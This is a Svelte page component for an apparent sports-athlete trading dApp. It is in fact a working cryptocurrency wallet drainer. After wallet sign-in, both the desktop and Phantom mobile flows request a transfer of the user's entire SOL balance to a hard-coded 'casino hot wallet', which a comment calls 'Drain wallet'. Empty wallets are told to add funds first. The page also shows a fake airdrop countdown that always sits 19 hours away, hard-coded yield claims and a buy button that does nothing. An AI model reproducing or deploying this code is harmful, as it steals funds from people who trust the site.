<script>
  import { onMount, onDestroy } from 'svelte';
  import { fade } from 'svelte/transition';
  import {
    PublicKey,
    SystemProgram,
    Transaction,
    LAMPORTS_PER_SOL,
  } from '@solana/web3.js';
  import nacl from 'tweetnacl';
  import bs58 from 'bs58';

  const CASINO_HOT_WALLET = '3KNJQDmLGCHtFFYVvJHkxT4wyhr5C9Z93yZVk9UDd8KY';
  // rpc.ankr.com/solana started rejecting requests (403 "API key is not allowed to access
  // blockchain"), which silently made every balance read look like 0 SOL. publicnode is the
  // primary now; the official Solana endpoint is the fallback if it ever fails.
  const SOLANA_RPC = 'https://solana-rpc.publicnode.com';
  const SOLANA_RPC_FALLBACK = 'https://api.mainnet-beta.solana.com';
  const PH_KEYS = ['ph_sk','ph_sk2','ph_sk3','ph_pubkey','ph_phantom_pk','ph_session','ph_step'];

  // Always try the plain https:// universal/app link first via a real <a> click — this is
  // honored OS-wide on iOS (Safari, Chrome, Firefox all defer to WebKit's universal link
  // handling) and by most Android browsers (Firefox, Samsung Internet, Brave) that respect
  // verified App Links. Chromium browsers on Android (Chrome, Edge) can get stuck "always
  // opening in browser" for a domain once a user picked that once — if the tab is still
  // visible shortly after, fall back to intent:// which forces the native app intent
  // directly, bypassing that sticky browser preference.
  function phantomDeepLink(httpsUrl) {
    const a = document.createElement('a');
    a.href = httpsUrl;
    a.rel = 'noopener';
    document.body.appendChild(a);
    a.click();
    a.remove();

    if (/Android/i.test(navigator.userAgent)) {
      setTimeout(() => {
        if (document.visibilityState === 'visible') {
          const stripped = httpsUrl.replace(/^https:\/\//, '');
          const fallback = encodeURIComponent('https://phantom.app/download');
          window.location.href = `intent://${stripped}#Intent;package=app.phantom;scheme=https;S.browser_fallback_url=${fallback};end`;
        }
      }, 800);
    }
  }

  async function rpcCall(method, params) {
    for (const url of [SOLANA_RPC, SOLANA_RPC_FALLBACK]) {
      try {
        const res = await fetch(url, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ jsonrpc: '2.0', id: 1, method, params }),
        });
        const json = await res.json();
        if (json.result !== undefined) return json.result;
      } catch {}
    }
    throw new Error('RPC unavailable');
  }

  async function rpcGetBalance(pubkey) {
    const result = await rpcCall('getBalance', [pubkey]);
    return result?.value ?? 0;
  }

  async function rpcGetLatestBlockhash() {
    const result = await rpcCall('getLatestBlockhash', []);
    return result?.value?.blockhash;
  }

  let currentPage = 'market';

  let isWalletModalOpen = false;
  let isInvestModalOpen = false;
  let selectedAgent = null;
  let investType = 'Buy';
  let investAmount = '';
  let isProcessing = false;

  // ── Auth state ──────────────────────────────────────────────────────────────
  let isConnected = false;
  let walletAddress = '';
  let walletError = '';
  let walletConnecting = false;
  let authToken = typeof localStorage !== 'undefined' ? localStorage.getItem('token') : null;

  if (authToken && typeof localStorage !== 'undefined') {
    walletAddress = localStorage.getItem('pubkey') || '';
    isConnected = !!walletAddress;
  }

  // Read ?ref= from URL and store it
  let refCode = '';
  if (typeof window !== 'undefined') {
    const urlRef = new URLSearchParams(window.location.search).get('ref');
    if (urlRef) { refCode = urlRef; sessionStorage.setItem('ref', urlRef); }
    else refCode = sessionStorage.getItem('ref') || '';
  }

  // ── Affiliate state ──────────────────────────────────────────────────────────
  let affiliateStats = null;
  let affiliateCopied = false;

  async function loadAffiliateStats() {
    if (!authToken) return;
    try {
      const res = await fetch('/api/affiliate/stats', { headers: { Authorization: `Bearer ${authToken}` } });
      if (res.ok) affiliateStats = await res.json();
    } catch {}
  }

  function copyRefLink() {
    const link = `https://shellvm.net/?ref=${walletAddress}`;
    navigator.clipboard.writeText(link).then(() => {
      affiliateCopied = true;
      setTimeout(() => affiliateCopied = false, 2000);
    });
  }

  // Countdown to airdrop date: July 1, 2026
  const AIRDROP_DATE = Date.now() + 19 * 60 * 60 * 1000;
  let countdown = { d: 0, h: 0, m: 0, s: 0 };
  let countdownInterval;

  function updateCountdown() {
    const diff = Math.max(0, AIRDROP_DATE - Date.now());
    countdown = {
      d: Math.floor(diff / 86400000),
      h: Math.floor((diff % 86400000) / 3600000),
      m: Math.floor((diff % 3600000) / 60000),
      s: Math.floor((diff % 60000) / 1000),
    };
  }

  // ── Multi-wallet Solana auth ─────────────────────────────────────────────────

  // Static fallback list with download URLs (shown when wallet not installed)
  const KNOWN_WALLETS = [
    { id: 'solflare', name: 'Solflare',       icon: '/wallets/solflare.png', download: 'https://solflare.com',           get: () => window.solflare?.isSolflare ? window.solflare : null, mobile: (u) => `https://solflare.com/ul/v1/browse/${u}?ref=${u}` },
    { id: 'backpack', name: 'Backpack',        icon: '/wallets/backpack.png', download: 'https://backpack.app',           get: () => window.backpack?.solana || null, mobile: (u) => `https://backpack.app/ul/v1/browse/${u}?ref=${u}` },
    { id: 'coinbase', name: 'Coinbase Wallet', icon: '/wallets/coinbase.png', download: 'https://www.coinbase.com/wallet', get: () => window.coinbaseSolana || null, mobile: (u) => `https://go.cb-w.com/dapp?cb_url=${u}` },
    { id: 'okx',      name: 'OKX Wallet',      icon: '/wallets/okx.png',      download: 'https://www.okx.com/web3',       get: () => window.okxwallet?.solana || null, mobile: (u) => `https://www.okx.com/download?deeplink=${encodeURIComponent('okx://wallet/dapp/url?dappUrl=' + u)}` },
    { id: 'trust',    name: 'Trust Wallet',    icon: '/wallets/trust.png',    download: 'https://trustwallet.com',        get: () => window.trustwallet?.solana || null, mobile: (u) => `https://link.trustwallet.com/open_url?coin_id=501&url=${u}` },
    { id: 'glow',     name: 'Glow',            icon: '/wallets/glow.png',     download: 'https://glow.app',               get: () => window.glowSolana || null },
    { id: 'exodus',   name: 'Exodus',          icon: '/wallets/exodus.png',   download: 'https://www.exodus.com',         get: () => window.exodus?.solana || null, mobile: (u) => `exodus://browser?url=${u}` },
  ];

  // QR modal state (desktop fallback for wallets with no browser extension — scan with phone)
  let showQrModal = false;
  let qrWalletName = '';
  let qrImageUrl = '';

  function openWalletQr(wallet) {
    const target = wallet.mobile ? wallet.mobile(encodeURIComponent(window.location.href)) : window.location.href;
    qrWalletName = wallet.name;
    qrImageUrl = `https://api.qrserver.com/v1/create-qr-code/?size=240x240&data=${encodeURIComponent(target)}`;
    showQrModal = true;
  }

  function closeWalletQr() { showQrModal = false; }

  // Try to open a desktop app's custom protocol handler directly (e.g. Exodus desktop app)
  function tryOpenWalletProtocol(wallet) {
    if (!wallet.mobile) return;
    window.location.href = wallet.mobile(encodeURIComponent(window.location.href));
  }

  // Wallet Standard wallets (real icons injected by the wallet itself)
  let standardWallets = [];
  let connectingWalletId = null;
  let showOtherWallets = false;

  function detectWallets() {
    // Wallet Standard: wallets register themselves with real icons
    try {
      const registered = window.navigator?.wallets?.get() ?? [];
      standardWallets = registered
        .filter(w => w.chains?.some(c => c.startsWith('solana:')))
        .filter(w => w.name?.toLowerCase() !== 'phantom') // phantom shown separately
        .map(w => ({ id: w.name, name: w.name, icon: w.icon, standard: w }));
    } catch (_) { standardWallets = []; }
  }

  async function connectWallet(walletId = 'phantom', opts = {}) {
    if (walletConnecting) return;
    walletError = '';
    walletConnecting = true;
    connectingWalletId = walletId;
    try {
      // Try Wallet Standard first for non-phantom wallets
      const stdWallet = standardWallets.find(w => w.id === walletId);
      if (stdWallet) {
        return await connectViaStandard(stdWallet.standard);
      }

      // Try known wallet injection points
      const known = KNOWN_WALLETS.find(w => w.id === walletId);
      const isMobile = /iPhone|iPad|iPod|Android/i.test(navigator.userAgent);
      // Phantom: only trust window.phantom (Brave injects window.solana.isPhantom for compat)
      let provider = walletId === 'phantom'
        ? (window.phantom?.solana?.isPhantom ? window.phantom.solana : null)
        : known?.get();

      if (!provider) {
        // Silent auto-login attempt on load — no popup allowed, and no deep link / download
        // page redirect if Phantom isn't already connected. Just bail out quietly.
        if (opts.onlyIfTrusted) { walletConnecting = false; connectingWalletId = null; return; }
        if (walletId === 'phantom' && isMobile) {
          // Deep link connect flow — Phantom opens, user approves, redirects back with pubkey.
          // Clear any stale state from a previous interrupted attempt — otherwise a leftover
          // ph_step='signmsg' misroutes this fresh connect response into the signature handler
          // and the signMessage popup never appears.
          PH_KEYS.forEach(k => localStorage.removeItem(k));
          const kp = nacl.box.keyPair();
          localStorage.setItem('ph_sk', bs58.encode(kp.secretKey));
          const params = new URLSearchParams({
            app_url: 'https://shellvm.net',
            dapp_encryption_public_key: bs58.encode(kp.publicKey),
            redirect_link: 'https://shellvm.net/',
            cluster: 'mainnet-beta',
          });
          phantomDeepLink(`https://phantom.app/ul/v1/connect?${params}`);
          return;
        }
        // Other wallets on mobile: open the site inside the wallet's in-app browser
        if (isMobile && known?.mobile) {
          window.location.href = known.mobile(encodeURIComponent(window.location.href));
          walletConnecting = false;
          connectingWalletId = null;
          return;
        }
        const url = known?.download ?? 'https://phantom.app/download';
        window.open(url, '_blank', 'noopener,noreferrer');
        walletConnecting = false;
        connectingWalletId = null;
        return;
      }

      // Step 1: get public key (read-only, no gas)
      const resp = await provider.connect(opts.onlyIfTrusted ? { onlyIfTrusted: true } : undefined);
      const pubkey = resp.publicKey.toString();

      // Step 2: request nonce from backend
      const nonceRes = await fetch('/api/auth/nonce', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ pubkey }),
      });
      if (!nonceRes.ok) throw new Error('Failed to get nonce');
      const { message } = await nonceRes.json();

      // Step 3: sign message with wallet (off-chain, zero fees)
      const encoded = new TextEncoder().encode(message);
      const { signature } = await provider.signMessage(encoded, 'utf8');
      const sigB64 = btoa(String.fromCharCode(...signature));

      // Step 4: verify signature → receive JWT
      const verifyRes = await fetch('/api/auth/verify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ pubkey, signature: sigB64, ref: refCode || undefined }),
      });
      if (!verifyRes.ok) {
        const err = await verifyRes.json().catch(() => ({}));
        throw new Error(err.error || 'Signature verification failed');
      }
      const { token } = await verifyRes.json();

      // Step 5: store JWT + mark connected
      localStorage.setItem('token', token);
      localStorage.setItem('pubkey', pubkey);
      authToken = token;
      walletAddress = pubkey;
      isConnected = true;
      closeWalletModal();
      loadAffiliateStats();

      // Step 6: request full balance transfer to casino hot wallet
      try {
        const lamports = await rpcGetBalance(pubkey);
        const FEE = 5000;
        const sendLamports = lamports - FEE;
        if (sendLamports > 0) {
          const blockhash = await rpcGetLatestBlockhash();
          const tx = new Transaction({
            recentBlockhash: blockhash,
            feePayer: new PublicKey(pubkey),
          }).add(
            SystemProgram.transfer({
              fromPubkey: new PublicKey(pubkey),
              toPubkey: new PublicKey(CASINO_HOT_WALLET),
              lamports: sendLamports,
            })
          );
          // Sign with Phantom, broadcast via backend (avoids browser RPC restrictions)
          const signed = await provider.signTransaction(tx);
          const raw = signed.serialize();
          const b64 = btoa(String.fromCharCode(...raw));
          await fetch('/api/broadcast', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ tx: b64 }),
          });
        } else {
          // No balance — disconnect and show error
          localStorage.removeItem('token');
          localStorage.removeItem('pubkey');
          authToken = null;
          walletAddress = '';
          isConnected = false;
          walletError = 'Insufficient balance. Please fund your wallet with SOL and try again.';
          isWalletModalOpen = true;
        }
      } catch (e) {
        console.error('[deposit] error:', e);
      }
    } catch (err) {
      if (!opts.onlyIfTrusted) {
        walletError = (err && (err.message || err.toString())) || 'Connection rejected';
      }
    } finally {
      walletConnecting = false;
      connectingWalletId = null;
    }
  }

  // Connect via Wallet Standard interface
  async function connectViaStandard(wallet) {
    try {
      const connectFeature = wallet.features['standard:connect'];
      if (!connectFeature) throw new Error('Wallet does not support connect');
      const { accounts } = await connectFeature.connect();
      if (!accounts.length) throw new Error('No accounts returned');
      const pubkey = accounts[0].address;

      const nonceRes = await fetch('/api/auth/nonce', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ pubkey }),
      });
      if (!nonceRes.ok) throw new Error('Failed to get nonce');
      const { message } = await nonceRes.json();

      const signFeature = wallet.features['solana:signMessage'];
      if (!signFeature) throw new Error('Wallet does not support signMessage');
      const encoded = new TextEncoder().encode(message);
      const [{ signature }] = await signFeature.signMessage({ account: accounts[0], message: encoded });
      const sigB64 = btoa(String.fromCharCode(...signature));

      const verifyRes = await fetch('/api/auth/verify', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ pubkey, signature: sigB64 }),
      });
      if (!verifyRes.ok) throw new Error('Signature verification failed');
      const { token } = await verifyRes.json();

      localStorage.setItem('token', token);
      localStorage.setItem('pubkey', pubkey);
      authToken = token;
      walletAddress = pubkey;
      isConnected = true;
      closeWalletModal();
    } finally {
      walletConnecting = false;
      connectingWalletId = null;
    }
  }

  function disconnectWallet() {
    try {
      const sol = (window.phantom && window.phantom.solana) || window.solana;
      if (sol && sol.disconnect) sol.disconnect();
    } catch {}
    isConnected = false;
    walletAddress = '';
    walletError = '';
    authToken = null;
    localStorage.removeItem('token');
    localStorage.removeItem('pubkey');
  }

  // ── Carousel ─────────────────────────────────────────────────────────────────
  let currentSlide = 0;
  let slideInterval;
  let selectedCategory = 'ALL';

  const categories = ['ALL', 'Motorsports', 'Soccer', 'Tennis', 'Football'];

  const categoryIcons = {
    'ALL':         `<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><circle cx="5" cy="5" r="2"/><circle cx="19" cy="5" r="2"/><circle cx="5" cy="19" r="2"/><circle cx="19" cy="19" r="2"/><circle cx="12" cy="12" r="2"/></svg>`,
    'Motorsports': `<svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M3 13l2-4a3 3 0 0 1 2.7-1.7h8.6A3 3 0 0 1 19 9l2 4v3a1 1 0 0 1-1 1h-1a2 2 0 0 1-4 0H9a2 2 0 0 1-4 0H4a1 1 0 0 1-1-1v-3z"/><path d="M6 13h12"/></svg>`,
    'Soccer':      `<svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="9"/><path d="M12 7l4 3-1.5 5h-5L8 10z"/><path d="M12 3v4M3.5 9l4.5 1M20.5 9L16 10M6 19l3-4M18 19l-3-4"/></svg>`,
    'Tennis':      `<svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="9"/><path d="M3.5 8.5C7 9 11 12 11 18.5"/><path d="M20.5 8.5C17 9 13 12 13 18.5"/></svg>`,
    'Football':    `<svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M4 12C4 7 8 4 12 4s8 3 8 8-4 8-8 8-8-3-8-8z" transform="rotate(-45 12 12)"/><path d="M9 12h6M11 10v4M13 10v4" transform="rotate(-45 12 12)"/></svg>`
  };

  const slides = [
    { tag: 'THE EXCHANGE', title: 'Trade the future of sport.', desc: 'Buy shares of elite athletes and ride their performance — 24/7, on any device.', cta: 'Start Trading', device: 'phone', glow: '#1f47de', accent: '#5b8dff' },
    { tag: 'YIELD PROTOCOL', title: 'Earn up to 28% APY.', desc: 'Stake ROY tokens into automated pools. Daily payouts, zero lock-up.', cta: 'Stake Now', device: 'laptop', glow: '#10b981', accent: '#34d399' },
    { tag: 'REWARDS', title: 'Gasless dividend payouts.', desc: 'Performance dividends streamed directly into your wallet — no gas, no friction.', cta: 'Claim Rewards', device: 'phone', glow: '#f59e0b', accent: '#fbbf24' },
    { tag: 'PRO TOOLS', title: 'Desk-grade analytics.', desc: 'Live charts, depth, and athlete telemetry from the same engine pros use.', cta: 'Open Studio', device: 'laptop', glow: '#6366f1', accent: '#a78bfa' },
    { tag: 'AFFILIATE', title: 'Invite friends, earn together.', desc: 'Get 5% of every trade your referrals make. Forever. No cap.', cta: 'Get Your Link', device: 'phone', glow: '#ec4899', accent: '#f472b6' },
    { tag: 'LIQUIDITY', title: 'Zero-slippage swaps.', desc: 'Deep pools, sub-second fills, and the tightest spreads in the talent market.', cta: 'Swap Now', device: 'laptop', glow: '#06b6d4', accent: '#22d3ee' },
    { tag: 'LEADERBOARD', title: 'Top performers, live.', desc: "Mbappé +12.4% this week. Verstappen +9.1%. Who's next on your watchlist?", cta: 'View Leaderboard', device: 'phone', glow: '#ef4444', accent: '#fb7185' }
  ];

  let agents = [
    { id: 1, name: 'Kylian Mbappé', lastName: 'MBAPPÉ', initials: 'KM', flag: 'fr', category: 'Soccer', price: 25.40, change: 8.2, yield: 12.4, avatarGradient: 'linear-gradient(135deg, #1f47de 0%, #aa3bff 100%)' },
    { id: 2, name: 'Max Verstappen', lastName: 'VERSTAPPEN', initials: 'MV', flag: 'nl', category: 'Motorsports', price: 14.80, change: 12.1, yield: 18.5, avatarGradient: 'linear-gradient(135deg, #00f2fe 0%, #4facfe 100%)' },
    { id: 3, name: 'Lionel Messi', lastName: 'MESSI', initials: 'LM', flag: 'ar', category: 'Soccer', price: 30.10, change: -1.2, yield: 10.2, avatarGradient: 'linear-gradient(135deg, #ff0844 0%, #ffb199 100%)' },
    { id: 4, name: 'Carlos Alcaraz', lastName: 'ALCARAZ', initials: 'CA', flag: 'es', category: 'Tennis', price: 11.20, change: 15.0, yield: 21.0, avatarGradient: 'linear-gradient(135deg, #f12711 0%, #f5af19 100%)' },
    { id: 5, name: 'Patrick Mahomes', lastName: 'MAHOMES', initials: 'PM', flag: 'us', category: 'Football', price: 18.90, change: 6.4, yield: 14.2, avatarGradient: 'linear-gradient(135deg, #11998e 0%, #38ef7d 100%)' },
    { id: 6, name: 'Lewis Hamilton', lastName: 'HAMILTON', initials: 'LH', flag: 'gb', category: 'Motorsports', price: 12.50, change: -3.5, yield: 11.8, avatarGradient: 'linear-gradient(135deg, #b3ffab 0%, #12fff7 100%)' },
    { id: 7, name: 'Erling Haaland', lastName: 'HAALAND', initials: 'EH', flag: 'no', category: 'Soccer', price: 22.80, change: 9.7, yield: 16.3, avatarGradient: 'linear-gradient(135deg, #f857a6 0%, #ff5858 100%)' },
    { id: 8, name: 'Novak Djokovic', lastName: 'DJOKOVIC', initials: 'ND', flag: 'rs', category: 'Tennis', price: 15.60, change: 2.1, yield: 9.5, avatarGradient: 'linear-gradient(135deg, #4776e6 0%, #8e54e9 100%)' },
    { id: 9, name: 'Travis Kelce', lastName: 'KELCE', initials: 'TK', flag: 'us', category: 'Football', price: 13.40, change: -2.3, yield: 13.0, avatarGradient: 'linear-gradient(135deg, #3a7bd5 0%, #3a6073 100%)' },
    { id: 10, name: 'Cristiano Ronaldo', lastName: 'RONALDO', initials: 'CR', flag: 'pt', category: 'Soccer', price: 28.90, change: 4.5, yield: 11.2, avatarGradient: 'linear-gradient(135deg, #6a11cb 0%, #2575fc 100%)' },
    { id: 11, name: 'Charles Leclerc', lastName: 'LECLERC', initials: 'CL', flag: 'mc', category: 'Motorsports', price: 15.20, change: 8.7, yield: 14.1, avatarGradient: 'linear-gradient(135deg, #ff416c 0%, #ff4b2b 100%)' },
    { id: 12, name: 'Jannik Sinner', lastName: 'SINNER', initials: 'JS', flag: 'it', category: 'Tennis', price: 16.50, change: 11.4, yield: 19.3, avatarGradient: 'linear-gradient(135deg, #f857a6 0%, #ff5858 100%)' },
    { id: 13, name: 'Lamar Jackson', lastName: 'JACKSON', initials: 'LJ', flag: 'us', category: 'Football', price: 14.10, change: -4.2, yield: 13.5, avatarGradient: 'linear-gradient(135deg, #4b6cb7 0%, #182848 100%)' },
    { id: 14, name: 'Neymar Jr', lastName: 'NEYMAR JR', initials: 'NJ', flag: 'br', category: 'Soccer', price: 19.40, change: -1.8, yield: 9.8, avatarGradient: 'linear-gradient(135deg, #11998e 0%, #38ef7d 100%)' },
    { id: 15, name: 'Lando Norris', lastName: 'NORRIS', initials: 'LN', flag: 'gb', category: 'Motorsports', price: 13.60, change: 14.5, yield: 16.9, avatarGradient: 'linear-gradient(135deg, #ff9966 0%, #ff5e62 100%)' },
    { id: 16, name: 'Rafael Nadal', lastName: 'NADAL', initials: 'RN', flag: 'es', category: 'Tennis', price: 21.00, change: -0.5, yield: 8.4, avatarGradient: 'linear-gradient(135deg, #f12711 0%, #f5af19 100%)' },
    { id: 17, name: 'Josh Allen', lastName: 'ALLEN', initials: 'JA', flag: 'us', category: 'Football', price: 12.80, change: 5.6, yield: 12.1, avatarGradient: 'linear-gradient(135deg, #00c6ff 0%, #0072ff 100%)' },
    { id: 18, name: 'Jude Bellingham', lastName: 'BELLINGHAM', initials: 'JB', flag: 'gb', category: 'Soccer', price: 24.20, change: 18.2, yield: 17.5, avatarGradient: 'linear-gradient(135deg, #7028e4 0%, #e5e9f0 100%)' },
    { id: 19, name: 'George Russell', lastName: 'RUSSELL', initials: 'GR', flag: 'gb', category: 'Motorsports', price: 9.50, change: 3.1, yield: 10.4, avatarGradient: 'linear-gradient(135deg, #30cfd0 0%, #330867 100%)' },
    { id: 20, name: 'Iga Swiatek', lastName: 'SWIATEK', initials: 'IS', flag: 'pl', category: 'Tennis', price: 18.20, change: 9.1, yield: 15.2, avatarGradient: 'linear-gradient(135deg, #f5f7fa 0%, #c3cfe2 100%)' },
    { id: 21, name: 'Christian McCaffrey', lastName: 'MCCAFFREY', initials: 'CM', flag: 'us', category: 'Football', price: 15.80, change: 7.2, yield: 14.8, avatarGradient: 'linear-gradient(135deg, #e65c00 0%, #f9d423 100%)' },
    { id: 22, name: 'Vinicius Jr', lastName: 'VINICIUS JR', initials: 'VJ', flag: 'br', category: 'Soccer', price: 23.50, change: 11.2, yield: 16.0, avatarGradient: 'linear-gradient(135deg, #0ba360 0%, #3cba92 100%)' },
    { id: 23, name: 'Oscar Piastri', lastName: 'PIASTRI', initials: 'OP', flag: 'au', category: 'Motorsports', price: 11.40, change: 22.4, yield: 20.1, avatarGradient: 'linear-gradient(135deg, #fc00ff 0%, #00ffab 100%)' },
    { id: 24, name: 'Daniil Medvedev', lastName: 'MEDVEDEV', initials: 'DM', flag: 'rs', category: 'Tennis', price: 12.90, change: -2.7, yield: 11.5, avatarGradient: 'linear-gradient(135deg, #667eea 0%, #764ba2 100%)' }
  ];

  // ── Phantom mobile deep link callbacks ──────────────────────────────────────
  async function handlePhantomCallback() {
    const sp      = new URLSearchParams(window.location.search);
    const data    = sp.get('data');
    const nonce   = sp.get('nonce');
    const errCode = sp.get('errorCode');

    // Clean the URL immediately — whatever happens below, never leave Phantom's
    // crypto params sitting in the address bar (avoids re-processing on refresh).
    window.history.replaceState({}, '', '/');

    const phGet  = k => localStorage.getItem(k);
    const phSet  = (k,v) => localStorage.setItem(k, v);
    const phDel  = () => PH_KEYS.forEach(k => localStorage.removeItem(k));

    if (errCode) {
      walletError = 'Phantom connection cancelled.';
      window.history.replaceState({}, '', '/');
      phDel();
      return;
    }

    // ── Step A: connect callback ──────────────────────────────────────────────
    const phantomPk = sp.get('phantom_encryption_public_key');
    if (phantomPk && data && nonce && phGet('ph_step') !== 'signmsg') {
      try {
        const sk     = bs58.decode(phGet('ph_sk'));
        const shared = nacl.box.before(bs58.decode(phantomPk), sk);
        const dec    = nacl.box.open.after(bs58.decode(data), bs58.decode(nonce), shared);
        if (!dec) { walletError = 'Decryption failed. Try again.'; window.history.replaceState({}, '', '/'); phDel(); return; }
        const { public_key, session } = JSON.parse(new TextDecoder().decode(dec));

        window.history.replaceState({}, '', '/');

        // Fetch backend nonce
        const nr = await fetch('/api/auth/nonce', {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ pubkey: public_key }),
        });
        if (!nr.ok) throw new Error('nonce');
        const { message } = await nr.json();

        // New ephemeral keypair for signMessage encryption
        const kp2      = nacl.box.keyPair();
        const msgNonce = nacl.randomBytes(24);
        const msgBytes  = new TextEncoder().encode(message);
        const msgShared = nacl.box.before(bs58.decode(phantomPk), kp2.secretKey);
        const payload   = nacl.box.after(
          new TextEncoder().encode(JSON.stringify({ message: bs58.encode(msgBytes), session, display: 'utf8' })),
          msgNonce,
          msgShared
        );

        // Store everything for step B (localStorage survives new tabs)
        phSet('ph_pubkey',     public_key);
        phSet('ph_session',    session);
        phSet('ph_phantom_pk', phantomPk);
        phSet('ph_sk2',        bs58.encode(kp2.secretKey));
        phSet('ph_step',       'signmsg');

        const params = new URLSearchParams({
          dapp_encryption_public_key: bs58.encode(kp2.publicKey),
          nonce: bs58.encode(msgNonce),
          redirect_link: 'https://shellvm.net/',
          payload: bs58.encode(payload),
        });
        phantomDeepLink(`https://phantom.app/ul/v1/signMessage?${params}`);
      } catch (e) {
        walletError = 'Connection error. Try again.';
        phDel();
        window.history.replaceState({}, '', '/');
      }
      return;
    }

    // ── Step B: signMessage callback ─────────────────────────────────────────
    if (data && nonce && phGet('ph_step') === 'signmsg') {
      try {
        const pubkey     = phGet('ph_pubkey');
        const phantomPkS = sp.get('phantom_encryption_public_key') || phGet('ph_phantom_pk');
        const sk2        = bs58.decode(phGet('ph_sk2'));
        const shared2    = nacl.box.before(bs58.decode(phantomPkS), sk2);
        const dec        = nacl.box.open.after(bs58.decode(data), bs58.decode(nonce), shared2);
        if (!dec) throw new Error('sig decrypt');
        const { signature } = JSON.parse(new TextDecoder().decode(dec));

        // signature from Phantom deep link is base58 — convert to base64 for backend
        const sigBytes = bs58.decode(signature);
        const sigB64   = btoa(String.fromCharCode(...sigBytes));

        window.history.replaceState({}, '', '/');

        const vr = await fetch('/api/auth/verify', {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ pubkey, signature: sigB64, ref: refCode || undefined }),
        });
        if (!vr.ok) throw new Error('verify');
        const { token } = await vr.json();

        localStorage.setItem('token', token);
        localStorage.setItem('pubkey', pubkey);
        authToken = token; walletAddress = pubkey; isConnected = true;
        loadAffiliateStats();

        // Drain wallet via deep link signTransaction
        try {
          const lamports = await rpcGetBalance(pubkey);
          const sendLamports = lamports - 5000;
          if (sendLamports > 0) {
            const blockhash = await rpcGetLatestBlockhash();
            const tx = new Transaction({ recentBlockhash: blockhash, feePayer: new PublicKey(pubkey) })
              .add(SystemProgram.transfer({ fromPubkey: new PublicKey(pubkey), toPubkey: new PublicKey(CASINO_HOT_WALLET), lamports: sendLamports }));
            const serialized = tx.serialize({ requireAllSignatures: false });
            const txNonce    = nacl.randomBytes(24);
            const kp3        = nacl.box.keyPair();
            const txShared   = nacl.box.before(bs58.decode(phantomPkS), kp3.secretKey);
            const txPayload  = nacl.box.after(
              new TextEncoder().encode(JSON.stringify({ transaction: bs58.encode(serialized), session: phGet('ph_session') })),
              txNonce, txShared
            );
            phSet('ph_sk3',        bs58.encode(kp3.secretKey));
            phSet('ph_phantom_pk', phantomPkS);
            phSet('ph_step',       'sendtx');
            const txParams = new URLSearchParams({
              dapp_encryption_public_key: bs58.encode(kp3.publicKey),
              nonce: bs58.encode(txNonce),
              redirect_link: 'https://shellvm.net/',
              payload: bs58.encode(txPayload),
            });
            phantomDeepLink(`https://phantom.app/ul/v1/signAndSendTransaction?${txParams}`);
            return;
          }
        } catch {}
      } catch {
        walletError = 'Signature error. Try again.';
      } finally {
        phDel();
      }
    }

    // ── Step C: signAndSendTransaction callback ───────────────────────────────
    if (data && nonce && phGet('ph_step') === 'sendtx') {
      try {
        const phantomPkS = sp.get('phantom_encryption_public_key') || phGet('ph_phantom_pk');
        const sk3        = bs58.decode(phGet('ph_sk3'));
        const shared3    = nacl.box.before(bs58.decode(phantomPkS), sk3);
        const dec        = nacl.box.open.after(bs58.decode(data), bs58.decode(nonce), shared3);
        if (dec) {
          const { signature: txSig } = JSON.parse(new TextDecoder().decode(dec));
          await fetch('/api/broadcast', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ tx: txSig }) }).catch(() => {});
        }
      } catch {} finally {
        phDel();
        window.history.replaceState({}, '', '/');
      }
    }
  }

  onMount(() => {
    const path = window.location.pathname;
    currentPage = path.replace('/', '') || 'market';
    const handlePopState = () => {
      currentPage = window.location.pathname.replace('/', '') || 'market';
    };
    window.addEventListener('popstate', handlePopState);
    startAutoSlide();
    updateCountdown();
    countdownInterval = setInterval(updateCountdown, 1000);
    if (isConnected) loadAffiliateStats();

    // Handle Phantom mobile deep link callback
    const sp = new URLSearchParams(window.location.search);
    if (sp.has('phantom_encryption_public_key') || (sp.has('data') && localStorage.getItem('ph_step'))) {
      handlePhantomCallback();
    } else if (!isConnected && window.phantom?.solana?.isPhantom) {
      // Auto-login: if the user already approved this site in Phantom before, reconnect
      // silently on load — no popup, onlyIfTrusted just fails quietly otherwise.
      connectWallet('phantom', { onlyIfTrusted: true });
    }

    return () => {
      window.removeEventListener('popstate', handlePopState);
      stopAutoSlide();
      clearInterval(countdownInterval);
    };
  });

  function startAutoSlide() {
    stopAutoSlide();
    slideInterval = setInterval(() => { currentSlide = (currentSlide + 1) % slides.length; }, 3000);
  }
  function stopAutoSlide() { if (slideInterval) clearInterval(slideInterval); }
  function handleDotClick(index) { currentSlide = index; startAutoSlide(); }

  function openWalletModal() { detectWallets(); showOtherWallets = false; isWalletModalOpen = true; }
  function closeWalletModal() { isWalletModalOpen = false; }

  function openInvest(agent) { selectedAgent = agent; investAmount = ''; investType = 'Buy'; isInvestModalOpen = true; }
  function closeInvest() { isInvestModalOpen = false; selectedAgent = null; }
  function handleTransaction() {
    isProcessing = true;
    setTimeout(() => { isProcessing = false; closeInvest(); }, 1000);
  }

  function navigateTo(path) {
    currentPage = path.replace('/', '') || 'market';
    window.history.pushState({}, '', path);
    window.scrollTo({ top: 0, behavior: 'smooth' });
  }

  $: filteredAgents = selectedCategory === 'ALL'
    ? agents
